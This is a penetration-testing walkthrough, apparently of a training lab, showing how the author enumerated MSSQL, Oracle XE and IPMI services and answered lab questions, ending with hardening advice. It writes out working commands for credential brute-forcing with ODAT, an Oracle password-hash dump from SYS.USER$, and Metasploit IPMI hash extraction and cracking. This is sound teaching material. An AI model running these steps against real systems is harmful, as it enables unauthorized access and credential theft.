# 🎯 Pentest Walkthrough: MSSQL, Oracle, and IPMI Enumeration with Password Extraction  
**Author:** Muhammed Kir Ahmet

---

## 🧠 Summary  
This engagement focused on enumerating multiple database technologies and services across four target IPs. The primary objectives included service discovery, credential brute-forcing, data extraction, and password/hash retrieval.

We leveraged tools like nmap, impacket, odat.py, and Metasploit to enumerate MSSQL, Oracle, and IPMI, extracting sensitive configuration, credentials, and hashes from each.

---

## 🔍 Target 1: MSSQL Enumeration — 10.X.249.X

### ✅ Q1: What is the hostname of the MSSQL server?

#### 🎯 How I Found It  
I launched a detailed MSSQL Nmap enumeration with multiple scripts:

```bash
sudo nmap --script ms-sql-info,ms-sql-ntlm-info \
  --script-args mssql.instance-port=1433,mssql.username=sa,mssql.password= \
  -sV -p1433 10.129.249.8
```

The script output revealed NTLM-related metadata including:

```
| ms-sql-ntlm-info:
|   Target_Name: ILF-XXX
|   NetBIOS_Computer_Name: ILF-XXX
```

✅ Hostname identified

### ✅ Q2: What non-default database is present?

#### 🎯 How I Found It  
Using valid MSSQL credentials (backdoor:Password1) and Impacket’s mssqlclient.py:

```bash
python3 mssqlclient.py 'backdoor:Password1@10.X.249.X' -windows-auth
```

After successful login, I listed available databases:

```sql
select name from sys.databases;
```

The result included:

```
master, tempdb, model, msdb, XXXXX
```

✅ Non-default DB found

---

## 🛢️ Target 2: Oracle XE Enumeration — 10.129.205.19

### ✅ Q3: What is the password hash of the user DBSNMP?

#### 🎯 How I Found It  

**Step 1: SID Discovery with ODAT**

```bash
python3 odat.py all -s 10.X.205.X
```

ODAT identified XE as a valid SID and service name:

```
[+] SIDs found on the server: XE
[+] Service Name(s): XE, XEXDB
```

**Step 2: Bruteforce Accounts**

ODAT revealed valid credentials:

```
[+] Valid credentials found: s***/t****
```

**Step 3: Connect with SQL*Plus**

```bash
sqlplus s**/t**@10.X.205.X/XE as sysdba
```

Once connected, I dumped hashes from Oracle’s internal SYS.USER$ table:

```sql
SELECT name, password FROM sys.user$;
```

Result included:

```
DBSNMP  *************
```

✅ Extracted DBSNMP password hash: E*******

---

## 🧰 Target 3: IPMI Enumeration & Hash Extraction — 10.x.125.x

### ✅ Q4: What username is configured for IPMI access?  
### ✅ Q5: What is the cleartext password?

#### 🎯 How I Found It  

**Step 1: Check IPMI Version & Capabilities**

```console
msf6 > use auxiliary/scanner/ipmi/ipmi_version
msf6 auxiliary(scanner/ipmi/ipmi_version) > set RHOSTS 10.x.125.x
run
```

Output:

```
IPMI - UserAuth(auth_user, non_null_user) PassAuth(password, md5, md2, null)
```

**Step 2: Dump Hashes with Metasploit**

```console
use auxiliary/scanner/ipmi/ipmi_dumphashes
set RHOSTS 10.x.125.x
run
```

Output revealed the hash and cracked password:

```
[+] Hash for user 'a******' matches password 't*****'
```

✅ IPMI Username  
✅ Password

---

## 🔐 Security Recommendations

### 📌 MSSQL
- Disable or remove accounts with weak credentials (backdoor:Password1)
- Use least privilege principles for user accounts
- Enforce multi-factor authentication (MFA) for administrative DB access

### 📌 Oracle DB
- Lock unused accounts (DBSNMP, SCOTT) or remove them entirely
- Restrict access to internal tables like sys.user$
- Consider upgrading from Oracle XE if advanced access controls are needed

### 📌 IPMI
- Never expose IPMI interfaces to untrusted networks
- Change default usernames (admin) and enforce strong passwords
- Use VPN or management VLANs for out-of-band interfaces
- Regularly update BMC firmware

---

## 💬 Wrapping Up  
This walkthrough demonstrates how easy it is to extract sensitive data from misconfigured services:

- Default creds? 🔓
- Internal tables exposed? 🧼
- IPMI still open and unencrypted? 🧯

Every unnecessary open service, default password, or weak account is an entry point. Harden your systems, audit regularly, and simulate real-world attacks like this to stay ahead.
